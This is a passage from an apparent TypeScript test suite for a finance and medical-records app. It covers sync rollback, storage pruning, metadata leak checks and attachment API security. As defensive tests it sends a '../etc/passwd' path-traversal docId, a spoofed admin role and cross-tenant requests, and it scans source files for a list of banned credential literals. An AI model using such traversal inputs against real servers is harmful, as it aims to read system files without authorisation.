        inMemRollbackDom.sandbox.localStorage.getItem('pro_stock') === null &&
        inMemRollbackDom.storage.get('pro_accounts') === '' &&
        inMemRollbackDom.storage.get('pro_pharmacy') === edgeOriginals.nonJsonPharmacy &&
        inMemRollbackDom.sandbox.window.transactions === origWinTxRef &&
        inMemRollbackDom.sandbox.window.pharmacyData === origWinPharmRef &&
        inMemRollbackDom.sandbox.window.accounts === origWinAccountsRef &&
        !Object.prototype.hasOwnProperty.call(inMemRollbackDom.sandbox.window, 'stockData') &&
        JSON.parse(inMemRollbackDom.storage.get('forecaster_github_sync_config') || '{}').lastSync === origLastSync &&
        inMemRollbackDom.storage.has('forecaster_github_pre_restore_recovery_v1') &&
        !inMemRollbackDom.toasts.some(t => t.variant === 'success') &&
        inMemRollbackDom.toasts.some(t => t.variant === 'error'),
        'AtomicGitHub 17.5j-B1: In-memory window.* setter exception after storage commit triggers full storage & memory rollback (RESTORE_FAILED_ROLLED_BACK)'
      );

      // B2: In-memory update failure + storage rollback failure -> RESTORE_FAILED_RECOVERY_REQUIRED
      const inMemPlusStorageFailDom = createAtomicTestEnv(
        {
          forecaster_github_sync_config: JSON.stringify({ mode: 'gist', gistId: 'gist_atomic_1', lastSync: origLastSync }),
          pro_transactions: edgeOriginals.jsonTx
          // pro_stock ABSENT -> written during Phase B, removeItem fails during Phase C triggered by window.accounts throw
        },
        {
          remoteContent: atomicEncryptedRemote,
          storageHooks: (ls) => {
            const origRemove = ls.removeItem;
            ls.removeItem = (k: string) => {
              if (k === 'pro_stock') {
                throw new Error('SecurityError: removeItem blocked during post-in-memory rollback');
              }
              return origRemove(k);
            };
          }
        }
      );
      Object.defineProperty(inMemPlusStorageFailDom.sandbox.window, 'accounts', {
        configurable: true,
        enumerable: true,
        get() { return origWinAccountsRef; },
        set() { throw new Error('Simulated in-memory setter failure'); }
      });
      const inMemStorageRbFailOk = await inMemPlusStorageFailDom.sandbox.window.ForecasterGitHubSync.pullFromGitHub({
        passphrase: strongPass,
        skipReload: true
      });
      const inMemOutcomeB2 = inMemPlusStorageFailDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome;
      assert(
        inMemStorageRbFailOk === false &&
        inMemOutcomeB2?.status === 'RESTORE_FAILED_RECOVERY_REQUIRED' &&
        inMemOutcomeB2?.rollbackFailures?.some((f: any) => f.storageKey === 'pro_stock') &&
        inMemPlusStorageFailDom.storage.has('forecaster_github_pre_restore_recovery_v1') &&
        inMemPlusStorageFailDom.getOrCreateEl('gh-sync-snapshot-banner', 'div').textContent.includes('CRITICAL RECOVERY REQUIRED'),
        'AtomicGitHub 17.5j-B2: In-memory failure followed by storage rollback failure reports RESTORE_FAILED_RECOVERY_REQUIRED and keeps recovery snapshot intact'
      );

      // B3: In-memory update failure + in-memory rollback failure -> RESTORE_FAILED_RECOVERY_REQUIRED
      const inMemDoubleFailDom = createAtomicTestEnv(
        {
          forecaster_github_sync_config: JSON.stringify({ mode: 'gist', gistId: 'gist_atomic_1', lastSync: origLastSync }),
          pro_transactions: edgeOriginals.jsonTx
        },
        { remoteContent: atomicEncryptedRemote }
      );
      let winTxCurrentVal: any = origWinTxRef;
      let winTxWriteCount = 0;
      Object.defineProperty(inMemDoubleFailDom.sandbox.window, 'transactions', {
        configurable: true,
        enumerable: true,
        get() { return winTxCurrentVal; },
        set(nextVal: any) {
          winTxWriteCount++;
          if (winTxWriteCount >= 2) {
            throw new Error('Simulated in-memory rollback setter failure');
          }
          winTxCurrentVal = nextVal;
        }
      });
      Object.defineProperty(inMemDoubleFailDom.sandbox.window, 'accounts', {
        configurable: true,
        enumerable: true,
        get() { return origWinAccountsRef; },
        set() { throw new Error('Simulated in-memory accounts failure'); }
      });
      const inMemDoubleOk = await inMemDoubleFailDom.sandbox.window.ForecasterGitHubSync.pullFromGitHub({
        passphrase: strongPass,
        skipReload: true
      });
      const inMemOutcomeB3 = inMemDoubleFailDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome;
      assert(
        inMemDoubleOk === false &&
        inMemOutcomeB3?.status === 'RESTORE_FAILED_RECOVERY_REQUIRED' &&
        inMemOutcomeB3?.rollbackFailures?.some((f: any) => f.storageKey === 'window.transactions') &&
        inMemDoubleFailDom.storage.get('pro_transactions') === edgeOriginals.jsonTx &&
        inMemDoubleFailDom.storage.has('forecaster_github_pre_restore_recovery_v1'),
        'AtomicGitHub 17.5j-B3: Failure to restore in-memory window.* reference during Phase C reports RESTORE_FAILED_RECOVERY_REQUIRED'
      );

      // 17.5h Verified mirror parity between src/scripts/github-sync.js and public/scripts/github-sync.js
      const ghSrcBuf = fs.readFileSync(path.resolve(process.cwd(), 'src/scripts/github-sync.js'));
      const ghPubBuf = fs.readFileSync(path.resolve(process.cwd(), 'public/scripts/github-sync.js'));
      assert(
        ghSrcBuf.equals(ghPubBuf),
        'SyncParity 17.5h: src/scripts/github-sync.js matches public/scripts/github-sync.js byte-for-byte after atomic restore update'
      );
    } finally {
      await p1123Srv.stop(true);
    }

    // 13.10 Hardcoded credential scan across runtime source & frontend assets
    const forbiddenLiterals = [makeLegacyBannedInput('demo'), 'usr_peter_badir', 'peter@badir.com'];
    const filesToScan = [
      path.resolve(process.cwd(), 'server.ts'),
      path.resolve(process.cwd(), 'index.html'),
      path.resolve(process.cwd(), 'landing.html'),
      path.resolve(process.cwd(), '.env.example')
    ];
    const collectJsFiles = (dir: string) => {
      if (!fs.existsSync(dir)) return;
      for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
        const full = path.join(dir, entry.name);
        if (entry.isDirectory()) collectJsFiles(full);
        else if (/\.(js|ts|tsx|jsx|html)$/.test(entry.name)) filesToScan.push(full);
      }
    };
    collectJsFiles(path.resolve(process.cwd(), 'src'));
    collectJsFiles(path.resolve(process.cwd(), 'public'));

    const detectedCredHits: string[] = [];
    for (const filePath of filesToScan) {
      const text = fs.readFileSync(filePath, 'utf-8');
      for (const literal of forbiddenLiterals) {
        if (text.includes(literal)) {
          detectedCredHits.push(`${path.relative(process.cwd(), filePath)} contains ${literal}`);
        }
      }
      if (/Password123!/.test(text)) {
        detectedCredHits.push(`${path.relative(process.cwd(), filePath)} contains Password123!`);
      }
    }
    assert(
      detectedCredHits.length === 0,
      'CredScan 13.10: Zero hardcoded privileged/demo credentials or legacy IDs in server, frontend, or .env.example',
      detectedCredHits.join('; ')
    );

    // =========================================================================
    // 18. Metadata Security, Leak Prevention, Parity & Post-Sync Storage Lifecycle
    // =========================================================================
    console.log('\n--- Test Category 18: Metadata Security, Leak Prevention & Post-Sync Storage Lifecycle ---');
    const idxHtml = fs.readFileSync(path.resolve(process.cwd(), 'index.html'), 'utf-8');
    const landHtml = fs.readFileSync(path.resolve(process.cwd(), 'landing.html'), 'utf-8');
    const manifestJsonRaw = fs.readFileSync(path.resolve(process.cwd(), 'public/manifest.json'), 'utf-8');
    const manifestWebRaw = fs.readFileSync(path.resolve(process.cwd(), 'public/manifest.webmanifest'), 'utf-8');
    const receiptTsx = fs.readFileSync(path.resolve(process.cwd(), 'src/components/ReceiptWorkspace.tsx'), 'utf-8');
    const appCoreCodeSec = fs.readFileSync(path.resolve(process.cwd(), 'src/scripts/app-core.js'), 'utf-8');
    const appModCodeSec = fs.readFileSync(path.resolve(process.cwd(), 'src/scripts/app-modules.js'), 'utf-8');
    const extFeatCodeSec = fs.readFileSync(path.resolve(process.cwd(), 'src/scripts/extended-features.js'), 'utf-8');
    const wkCtrlCodeSec = fs.readFileSync(path.resolve(process.cwd(), 'src/scripts/workspace-controls.js'), 'utf-8');
    const cloudSyncCodeSec = fs.readFileSync(path.resolve(process.cwd(), 'src/scripts/cloud-sync.js'), 'utf-8');

    const hasGenericMeta =
      idxHtml.includes('<meta name="keywords"') &&
      idxHtml.includes('<meta name="twitter:card"') &&
      landHtml.includes('<meta name="keywords"') &&
      landHtml.includes('<meta name="twitter:card"') &&
      manifestJsonRaw.includes('"Forecaster Pro"') &&
      manifestWebRaw.includes('"Forecaster Pro"');
    const noDocTitleMutation = !/document\.title\s*=/.test(receiptTsx) && !/document\.title\s*=/.test(appCoreCodeSec);
    const noDomAttributeLeaks =
      !wkCtrlCodeSec.includes('dataset.privacyRaw') &&
      !appModCodeSec.includes('data-signature=') &&
      !extFeatCodeSec.includes('data-rental-url=');
    assert(
      hasGenericMeta && noDocTitleMutation && noDomAttributeLeaks,
      'MetaSec 18.1: Static generic metadata/manifests present, zero dynamic document.title leaks, and zero sensitive DOM attribute leaks',
      `genericMeta=${hasGenericMeta} noDocTitle=${noDocTitleMutation} noDomAttrs=${noDomAttributeLeaks}`
    );

    const fullMirrorPairs: Array<[string, string]> = [
      ['index.html', 'public/index.html'],
      ['landing.html', 'public/landing.html'],
      ['src/scripts/app-core.js', 'public/scripts/app-core.js'],
      ['src/scripts/app-modules.js', 'public/scripts/app-modules.js'],
      ['src/scripts/auth-manager.js', 'public/scripts/auth-manager.js'],
      ['src/scripts/cloud-sync.js', 'public/scripts/cloud-sync.js'],
      ['src/scripts/extended-features.js', 'public/scripts/extended-features.js'],
      ['src/scripts/github-sync.js', 'public/scripts/github-sync.js'],
      ['src/scripts/supabase-bridge.js', 'public/scripts/supabase-bridge.js'],
      ['src/scripts/workspace-controls.js', 'public/scripts/workspace-controls.js']
    ];
    const fullMismatches = fullMirrorPairs.filter(([a, b]) => {
      const aBuf = fs.readFileSync(path.resolve(process.cwd(), a));
      const bBuf = fs.readFileSync(path.resolve(process.cwd(), b));
      return !aBuf.equals(bBuf);
    });
    assert(
      fullMismatches.length === 0,
      'SyncParity 18.2: All HTML & src/scripts/* files match public/ mirrors byte-for-byte',
      fullMismatches.map(([a, b]) => `${a} !== ${b}`).join(', ')
    );

    // 18.3 ForecasterStorageLifecycle post-sync cleanup + protection guards
    const lifecycleDom = createMockDomEnv({
      forecaster_auth_token: 'tok_lifecycle_test',
      forecaster_auth_user: JSON.stringify({ id: 'usr_life_1', vaultId: 'life-vault', role: 'owner' }),
      pro_transactions: JSON.stringify([
        { id: 'tx_synced_1', amount: 150, type: 'expense', date: '2026-12-01' },
        { id: 'tx_pending_1', amount: 250, type: 'expense', date: '2026-12-01', syncStatus: 'pending' },
        { id: 'tx_edit_1', amount: 350, type: 'expense', date: '2026-12-01' }
      ]),
      pro_expenses: JSON.stringify([{ id: 'leg_1', amount: 10 }]),
      pro_income: JSON.stringify([{ id: 'leg_2', amount: 20 }]),
      pro_pharmacy: JSON.stringify([{ id: 'phm_synced_1', name: 'Panadol', quantity: 2 }]),
      pro_stock: JSON.stringify([{ id: 'stk_synced_1', name: 'Filter', quantity: 3 }]),
      pro_vehicles: JSON.stringify([{ id: 'veh_1', make: 'Maker', model: 'Sedan', plate: 'ABC 123' }]),
      pro_vehicle_fuel: JSON.stringify([{ id: 'fuel_1', vehicleId: 'veh_1', cost: 200 }]),
      pro_vehicle_maintenance: JSON.stringify([{ id: 'mnt_1', vehicleId: 'veh_1', totalCost: 400 }]),
      pro_rental_properties_v1: JSON.stringify([{ id: 'prop_1', name: 'Unit 1' }]),
      pro_rental_contracts_v1: JSON.stringify([{ id: 'rc_1', property: 'Unit 1' }]),
      pro_medical_cases_v1: JSON.stringify([
        {
          id: 'case_synced_1',
          title: 'Synced Case',
          visits: [{ visitId: 'v1', attachments: [{ docId: 'doc_1', fileName: 'a.pdf', dataUrl: 'data:application/pdf;base64,AAAA' }] }]
        },
        {
          id: 'case_edit_1',
          title: 'Editing Case',
          visits: [
            {
              visitId: 'v2',
              attachments: [
                { docId: 'doc_synced_in_edit', fileName: 'old.pdf', dataUrl: 'data:application/pdf;base64,OLD_B64' },
                { docId: 'doc_pending_in_edit', fileName: 'new.pdf', syncStatus: 'pending', dataUrl: 'data:application/pdf;base64,NEW_B64' }
              ]
            }
          ]
        }
      ]),
      pro_medical_deduction_logs_v1: JSON.stringify([
        { id: 'log_1', medicalCaseId: 'case_synced_1', itemNameSnapshot: 'Panadol' }
      ])
    });
    const editExpenseEl = lifecycleDom.getOrCreateEl('edit-expense-id', 'input');
    editExpenseEl.value = 'tx_edit_1';
    const medEditEl = lifecycleDom.getOrCreateEl('medcase-edit-id', 'input');
    medEditEl.value = 'case_edit_1';

    let usageRecalcCalls = 0;
    lifecycleDom.sandbox.window.estimateLocalStorageUsage = () => {
      usageRecalcCalls++;
      const stats = { usedChars: 123, quotaChars: 5242880, remainingChars: 5242757, pct: 0.01 };
      lifecycleDom.sandbox.window.lastLocalStorageUsageStats = stats;
      return stats;
    };
    lifecycleDom.sandbox.window.transactions = JSON.parse(lifecycleDom.storage.get('pro_transactions') || '[]');
    lifecycleDom.sandbox.window.pharmacyData = JSON.parse(lifecycleDom.storage.get('pro_pharmacy') || '[]');
    lifecycleDom.sandbox.window.stockData = JSON.parse(lifecycleDom.storage.get('pro_stock') || '[]');
    lifecycleDom.sandbox.window.medicalCases = JSON.parse(lifecycleDom.storage.get('pro_medical_cases_v1') || '[]');
    lifecycleDom.sandbox.window.medicalDeductionLogs = JSON.parse(lifecycleDom.storage.get('pro_medical_deduction_logs_v1') || '[]');

    vm.runInNewContext(cloudSyncCodeSec, lifecycleDom.sandbox);

    const lifecycleApi = lifecycleDom.sandbox.window.ForecasterStorageLifecycle;
    const unconfirmedPrune = lifecycleApi.pruneSyncedLocalStorage({ confirmed: false });
    lifecycleDom.storage.set('forecaster_cloud_pending_changes', 'true');
    const dirtyPrune = lifecycleApi.pruneSyncedLocalStorage({ confirmed: true });
    lifecycleDom.storage.delete('forecaster_cloud_pending_changes');

    lifecycleApi.markPendingReversal('maint', 'mnt_1');
    const confirmedPrune = lifecycleApi.pruneSyncedLocalStorage({ confirmed: true, source: 'unit_test' });
    const retainedTxns = JSON.parse(lifecycleDom.storage.get('pro_transactions') || '[]');
    const retainedCases = JSON.parse(lifecycleDom.storage.get('pro_medical_cases_v1') || '[]');
    const retainedMaint = JSON.parse(lifecycleDom.storage.get('pro_vehicle_maintenance') || '[]');
    const keptEditAttSynced = retainedCases[0]?.visits?.[0]?.attachments?.find((a: any) => a.docId === 'doc_synced_in_edit');
    const keptEditAttPending = retainedCases[0]?.visits?.[0]?.attachments?.find((a: any) => a.docId === 'doc_pending_in_edit');

    // Clear reversal and edit guards, then prune remaining confirmed items
    lifecycleApi.clearPendingReversals();
    editExpenseEl.value = '';
    medEditEl.value = '';
    lifecycleDom.sandbox.window.transactions = [{ id: 'tx_synced_1', amount: 150 }];
    lifecycleDom.sandbox.window.medicalCases = [{ id: 'case_synced_1', visits: [{ visitId: 'v1', attachments: [{ docId: 'doc_1', dataUrl: 'data:application/pdf;base64,AAAA' }] }] }];
    lifecycleDom.storage.set('pro_transactions', JSON.stringify(lifecycleDom.sandbox.window.transactions));
    lifecycleDom.storage.set('pro_medical_cases_v1', JSON.stringify(lifecycleDom.sandbox.window.medicalCases));
    const finalPrune = lifecycleApi.pruneSyncedLocalStorage({ confirmed: true, source: 'unit_test_final' });

    assert(
      unconfirmedPrune.pruned === false &&
      dirtyPrune.pruned === false &&
      confirmedPrune.pruned === true &&
      !lifecycleDom.storage.has('pro_pharmacy') &&
      !lifecycleDom.storage.has('pro_stock') &&
      !lifecycleDom.storage.has('pro_expenses') &&
      !lifecycleDom.storage.has('pro_income') &&
      !lifecycleDom.storage.has('pro_vehicles') &&
      !lifecycleDom.storage.has('pro_vehicle_fuel') &&
      !lifecycleDom.storage.has('pro_rental_contracts_v1') &&
      retainedMaint.length === 1 && retainedMaint[0].id === 'mnt_1' &&
      retainedTxns.length === 2 &&
      retainedTxns.some((t: any) => t.id === 'tx_pending_1') &&
      retainedTxns.some((t: any) => t.id === 'tx_edit_1') &&
      retainedCases.length === 1 && retainedCases[0].id === 'case_edit_1' &&
      !keptEditAttSynced?.dataUrl && keptEditAttSynced?.storagePruned === true &&
      keptEditAttPending?.dataUrl === 'data:application/pdf;base64,NEW_B64' &&
      usageRecalcCalls >= 1 &&
      finalPrune.pruned === true &&
      !lifecycleDom.storage.has('pro_transactions') &&
      !lifecycleDom.storage.has('pro_medical_cases_v1') &&
      !lifecycleDom.storage.has('pro_vehicle_maintenance') &&
      lifecycleDom.sandbox.window.medicalCases.length === 1 &&
      lifecycleDom.sandbox.window.medicalCases[0].visits[0].attachments[0].dataUrl === 'data:application/pdf;base64,AAAA',
      'StorageLifecycle 18.3: Post-sync pruning removes confirmed keys, preserves pending/active-edit/reversal items, strips synced attachment base64, recalculates quota, and keeps memory live',
      `unconf=${unconfirmedPrune.pruned} dirty=${dirtyPrune.pruned} txns=${retainedTxns.length} maint=${retainedMaint.length} finalRem=${finalPrune.removedKeys.length}`
    );

    // 18.4 Cloud Attachment API Security (Auth, Tenant Isolation, Demo Block, MIME/Size/Traversal, Streaming & Delete)
    const attUserA = await request('/api/auth/register', {
      method: 'POST',
      body: JSON.stringify({ name: 'Att Owner A', email: `att_a_${Date.now()}@testcorp.local`, password: makeTestCredential('att_a') })
    });
    const attUserB = await request('/api/auth/register', {
      method: 'POST',
      body: JSON.stringify({ name: 'Att Owner B', email: `att_b_${Date.now()}@testcorp.local`, password: makeTestCredential('att_b') })
    });
    const attTokA = attUserA.body.token;
    const attVaultA = attUserA.body.user.vaultId;
    const attTokB = attUserB.body.token;
    const samplePdfB64 = Buffer.from('%PDF-1.4\n%ForecasterTest\n').toString('base64');
    const validAttBody = {
      docId: 'doc_sec_test_1',
      fileName: 'lab.pdf',
      mimeType: 'application/pdf',
      category: 'lab_results',
      dataUrl: `data:application/pdf;base64,${samplePdfB64}`
    };

    const attUnauth = await request(`/api/cloud-sync/vault/${attVaultA}/attachments`, { method: 'POST', body: JSON.stringify(validAttBody) });
    const attCrossTenant = await request(`/api/cloud-sync/vault/${attVaultA}/attachments`, {
      method: 'POST',
      headers: { Authorization: `Bearer ${attTokB}` },
      body: JSON.stringify(validAttBody)
    });
    const attDemoBlocked = await request(`/api/cloud-sync/vault/demo-showcase-vault/attachments`, {
      method: 'POST',
      headers: { Authorization: `Bearer ${attTokA}` },
      body: JSON.stringify(validAttBody)
    });
    const attBadMime = await request(`/api/cloud-sync/vault/${attVaultA}/attachments`, {
      method: 'POST',
      headers: { Authorization: `Bearer ${attTokA}` },
      body: JSON.stringify({ ...validAttBody, mimeType: 'image/svg+xml', dataUrl: 'data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=' })
    });
    const tooLargeB64 = Buffer.alloc(5 * 1024 * 1024 + 64, 65).toString('base64');
    const attTooLarge = await request(`/api/cloud-sync/vault/${attVaultA}/attachments`, {
      method: 'POST',
      headers: { Authorization: `Bearer ${attTokA}` },
      body: JSON.stringify({ ...validAttBody, docId: 'doc_too_big', dataUrl: `data:application/pdf;base64,${tooLargeB64}` })
    });
    const attTraversal = await request(`/api/cloud-sync/vault/${attVaultA}/attachments`, {
      method: 'POST',
      headers: { Authorization: `Bearer ${attTokA}` },
      body: JSON.stringify({ ...validAttBody, docId: '../etc/passwd' })
    });
    const attUploadOk = await request(`/api/cloud-sync/vault/${attVaultA}/attachments`, {
      method: 'POST',
      headers: { Authorization: `Bearer ${attTokA}` },
      body: JSON.stringify(validAttBody)
    });
    const attRawRes = await fetch(`${activeBaseUrl}${attUploadOk.body.cloudUrl}?raw=1`, {
      headers: { Authorization: `Bearer ${attTokA}` }
    });
    const attRawCross = await request(`${attUploadOk.body.cloudUrl}?raw=1`, {
      headers: { Authorization: `Bearer ${attTokB}` }
    });
    const attDelOk = await request(`${attUploadOk.body.cloudUrl}`, {
      method: 'DELETE',
      headers: { Authorization: `Bearer ${attTokA}` }
    });
    const attAfterDel = await request(`${attUploadOk.body.cloudUrl}`, {
      headers: { Authorization: `Bearer ${attTokA}` }
    });

    assert(
      attUnauth.status === 401 &&
      attCrossTenant.status === 403 &&
      attDemoBlocked.status === 403 &&
      attBadMime.status === 400 &&
      attTooLarge.status === 413 &&
      attTraversal.status === 400 &&
      attUploadOk.status === 200 &&
      attUploadOk.body.storageBackend === 'cloud' &&
      attRawRes.status === 200 &&
      attRawRes.headers.get('x-content-type-options') === 'nosniff' &&
      (attRawRes.headers.get('cache-control') || '').includes('no-store') &&
      attRawCross.status === 403 &&
      attDelOk.status === 200 &&
      attAfterDel.status === 404,
      'CloudAttach 18.4: Enforces auth (401), vault isolation (403), Demo blocking (403), MIME/size/traversal guards, nosniff binary fetch, and deletion',
      `unauth=${attUnauth.status} cross=${attCrossTenant.status} demo=${attDemoBlocked.status} mime=${attBadMime.status} big=${attTooLarge.status} trav=${attTraversal.status} up=${attUploadOk.status} raw=${attRawRes.status} del=${attDelOk.status} afterDel=${attAfterDel.status}`
    );

    // 18.5 Sanitized Sync Queue (Zero PII), Demo Isolation & Feedback URL Privacy
    const sqDom = createMockDomEnv({
      forecaster_auth_token: 'tok_sq_test',
      forecaster_auth_user: JSON.stringify({ id: 'usr_sq_1', vaultId: 'sq-vault', role: 'owner' })
    });
    vm.runInNewContext(cloudSyncCodeSec, sqDom.sandbox);
    const sqApi = sqDom.sandbox.window.ForecasterSyncQueue;
    sqApi.enqueue('medical', 'case_secret_123', 'upsert');
    sqApi.enqueue('attachments', 'doc_secret_1', 'upload');
    sqApi.enqueue('pharmacy_stock', 'pro_pharmacy', 'upsert');
    sqApi.enqueue('vehicles', 'pro_vehicles', 'upsert');
    sqApi.enqueue('rentals', 'pro_rental_contracts_v1', 'upsert');
    sqApi.enqueue('transactions', 'pro_transactions', 'upsert');
    const injectedSanitized = sqApi.sanitizeEntry({
      module: 'medical',
      entityKey: 'case_1',
      op: 'upsert',
      status: 'pending',
      patientName: 'Sensitive Patient',
      amount: 9999,
      fileName: 'private.pdf',
      plate: 'XYZ 123',
      email: 'pii@example.com'
    });
    const preDemoQueue = sqApi.getAll();
    const queueRawStr = sqDom.storage.get('forecaster_sync_queue_v1') || '';
    const sbBridgeCode = fs.readFileSync(path.resolve(process.cwd(), 'src/scripts/supabase-bridge.js'), 'utf-8');
    const noFeedbackHashLeak = !sbBridgeCode.includes('window.location.pathname + window.location.hash');

    sqDom.storage.set('forecaster_is_demo', 'true');
    sqDom.sandbox.window.__forecasterClientDemoMode = true;
    const demoEnqueue = sqApi.enqueue('transactions', 'tx_demo_noop', 'upsert');
    const demoQueue = sqApi.getAll();

    assert(
      preDemoQueue.length === 6 &&
      injectedSanitized &&
      !('patientName' in injectedSanitized) &&
      !('amount' in injectedSanitized) &&
      !('fileName' in injectedSanitized) &&
      !('plate' in injectedSanitized) &&
      !('email' in injectedSanitized) &&
      !queueRawStr.includes('Sensitive Patient') &&
      demoEnqueue === null &&
      demoQueue.length === 0 &&
      noFeedbackHashLeak,
      'SyncQueue 18.5: Tracks all 5 operational modules + attachments with zero PII, blocks Demo writes, and excludes location.hash from feedback context',
      `preLen=${preDemoQueue.length} demoLen=${demoQueue.length} demoNull=${demoEnqueue === null} noHashLeak=${noFeedbackHashLeak}`
    );

    // 18.6 Beta Feedback Visibility Gating & Mobile Bottom Nav Profile Menu
    const authManagerUiCode = fs.readFileSync(path.resolve(process.cwd(), 'src/scripts/auth-manager.js'), 'utf-8');
    const betaDom = createMockDomEnv();
    const headerBetaBtn = betaDom.getOrCreateEl('header-beta-feedback-btn', 'button');
    headerBetaBtn.className = 'hidden items-center';
    const mobileBetaBtn = betaDom.getOrCreateEl('mobile-beta-feedback-btn', 'button');
    mobileBetaBtn.className = 'hidden fixed';
    const profileMenuBetaBtn = betaDom.getOrCreateEl('profile-menu-feedback-btn', 'button');
    profileMenuBetaBtn.className = 'hidden w-full';
    const drawerBetaBtn = betaDom.getOrCreateEl('drawer-beta-feedback-btn', 'button');
    drawerBetaBtn.className = 'hidden w-full';

    const profileMenuEl = betaDom.getOrCreateEl('profile-dropdown-menu', 'div');
    profileMenuEl.className = 'hidden';
    (profileMenuEl as any).removeAttribute = function(k: string) { delete this.attributes[k]; };
    const settingsMenuBtn = betaDom.getOrCreateEl('profile-menu-settings-btn', 'button');
    settingsMenuBtn.setAttribute('data-profile-menu-item', 'settings');
    (settingsMenuBtn as any).querySelector = () => null;
    (profileMenuEl as any).querySelectorAll = (sel: string) => (sel === '[data-profile-menu-item]' ? [settingsMenuBtn] : []);

    const mobileNavProfileBtn = betaDom.getOrCreateEl('mobile-nav-profile-btn', 'button');
    mobileNavProfileBtn.className = 'mobile-nav-item text-slate-600 dark:text-slate-300';
    const profileBackdrop = betaDom.getOrCreateEl('profile-menu-backdrop', 'div');
    profileBackdrop.className = 'hidden';
    (profileBackdrop as any).removeAttribute = function(k: string) { delete this.attributes[k]; };
    const settingsModal = betaDom.getOrCreateEl('unified-settings-modal', 'div');
    settingsModal.className = 'hidden';
    (profileMenuEl as any).appendChild = function() {};
    (profileMenuEl as any).insertBefore = function() {};

    vm.runInNewContext(authManagerUiCode, betaDom.sandbox);
    const authApi = betaDom.sandbox.window.ForecasterAuth;

    // Logged out -> not eligible
    authApi.syncBetaFeedbackButtons();
    const loggedOutHidden =
      !authApi.isEligibleBetaUser() &&
      !headerBetaBtn.classList.contains('sm:flex') &&
      mobileBetaBtn.classList.contains('hidden') &&
      profileMenuBetaBtn.classList.contains('hidden') &&
      drawerBetaBtn.classList.contains('hidden');

    // Spoofed profiles.role / user_metadata without app_admins, org membership, or beta flag -> denied
    betaDom.storage.set('forecaster_auth_token', 'tok_spoof');
    betaDom.storage.set('forecaster_auth_user', JSON.stringify({
      id: 'usr_spoof_1',
      authProvider: 'supabase',
      role: 'super_admin',
      isSuperAdmin: false,
      isAppAdmin: false,
      platformRole: null,
      hasWorkspaceMembership: false,
      workspaceRole: null,
      user_metadata: { role: 'app_admin' }
    }));
    authApi.syncBetaFeedbackButtons();
    const spoofedDenied = !authApi.isEligibleBetaUser() && mobileBetaBtn.classList.contains('hidden');

    // Demo Mode -> always denied even if beta flag is present
    betaDom.storage.set('forecaster_is_demo', 'true');
    betaDom.sandbox.window.__forecasterClientDemoMode = true;
    betaDom.storage.set('forecaster_auth_user', JSON.stringify({
      id: 'demo-user',
      isDemo: true,
      isBeta: true
    }));
    authApi.syncBetaFeedbackButtons();
    const demoDenied = !authApi.isEligibleBetaUser() && mobileBetaBtn.classList.contains('hidden');

    // Verified app_admin -> eligible
    betaDom.storage.delete('forecaster_is_demo');
    betaDom.sandbox.window.__forecasterClientDemoMode = false;
    betaDom.storage.set('forecaster_auth_user', JSON.stringify({
      id: 'usr_admin_1',
      authProvider: 'supabase',
      isSuperAdmin: false,
      isAppAdmin: true,
      platformRole: 'app_admin',
      hasWorkspaceMembership: false,
      workspaceRole: null
    }));
    authApi.syncBetaFeedbackButtons();
    const adminAllowed =
      authApi.isEligibleBetaUser() &&
      headerBetaBtn.classList.contains('sm:flex') &&
      !mobileBetaBtn.classList.contains('hidden') &&
      mobileBetaBtn.classList.contains('sm:hidden') &&
      !profileMenuBetaBtn.classList.contains('hidden') &&
      !drawerBetaBtn.classList.contains('hidden');

    // Verified organization_members role -> eligible
    betaDom.storage.set('forecaster_auth_user', JSON.stringify({
      id: 'usr_org_1',
      authProvider: 'supabase',
      isSuperAdmin: false,
      isAppAdmin: false,
      platformRole: null,
      hasWorkspaceMembership: true,
      workspaceRole: 'contributor'
    }));
    const orgMemberAllowed = authApi.isEligibleBetaUser();

    // Explicit beta user flag -> eligible
    betaDom.storage.set('forecaster_auth_user', JSON.stringify({
      id: 'usr_beta_1',
      authProvider: 'supabase',
      isSuperAdmin: false,
      isAppAdmin: false,
      platformRole: null,
      hasWorkspaceMembership: false,
      workspaceRole: null,
      isBeta: true
    }));
    const explicitBetaAllowed = authApi.isEligibleBetaUser();

    // Mobile bottom-sheet profile toggle + active blue highlight + explicit display/data-open + Settings active state + cleanup
    settingsModal.classList.remove('hidden');
    authApi.toggleProfileDropdown({ preventDefault() {}, stopPropagation() {} }, 'mobile');
    const mobileSheetOpened =
      profileMenuEl.getAttribute('data-anchor') === 'mobile-bottom' &&
      profileMenuEl.getAttribute('data-open') === 'true' &&
      profileMenuEl.style.display === 'block' &&
      profileBackdrop.getAttribute('data-open') === 'true' &&
      profileBackdrop.style.display === 'block' &&
      !profileMenuEl.classList.contains('hidden') &&
      !profileBackdrop.classList.contains('hidden') &&
      mobileNavProfileBtn.getAttribute('aria-expanded') === 'true' &&
      mobileNavProfileBtn.classList.contains('text-blue-600') &&
      !mobileNavProfileBtn.classList.contains('text-slate-600') &&
      settingsMenuBtn.getAttribute('aria-current') === 'true';

    authApi.closeProfileDropdown();
    const mobileSheetClosed =
      profileMenuEl.getAttribute('data-anchor') === null &&
      profileMenuEl.getAttribute('data-open') === null &&
      profileMenuEl.style.display === 'none' &&
      profileMenuEl.classList.contains('hidden') &&
      profileBackdrop.style.display === 'none' &&
      profileBackdrop.classList.contains('hidden') &&
      mobileNavProfileBtn.getAttribute('aria-expanded') === 'false' &&
      !mobileNavProfileBtn.classList.contains('text-blue-600') &&
      mobileNavProfileBtn.classList.contains('text-slate-600');

    // Signed-out updateUI keeps #mobile-bottom-nav visible (no .hidden) so #mobile-nav-profile-btn remains accessible
    const signedOutDom = createMockDomEnv();
    const soMobileNav = signedOutDom.getOrCreateEl('mobile-bottom-nav', 'nav');
    soMobileNav.className = 'md:hidden fixed bottom-0 flex';
    const soAuthTab = signedOutDom.getOrCreateEl('mobile-nav-more-btn', 'button');
    (soMobileNav as any).querySelectorAll = (sel: string) => (sel === '[data-mobile-auth-nav="true"]' ? [soAuthTab] : []);
    const soSignBtn = signedOutDom.getOrCreateEl('profile-menu-signout-btn', 'button');
    const soSignLabel = signedOutDom.getOrCreateEl('profile-menu-signout-label', 'span');
    vm.runInNewContext(authManagerUiCode, signedOutDom.sandbox);
    signedOutDom.sandbox.window.ForecasterAuth.updateUI();
    const signedOutNavVisible =
      !soMobileNav.classList.contains('hidden') &&
      soAuthTab.classList.contains('hidden') &&
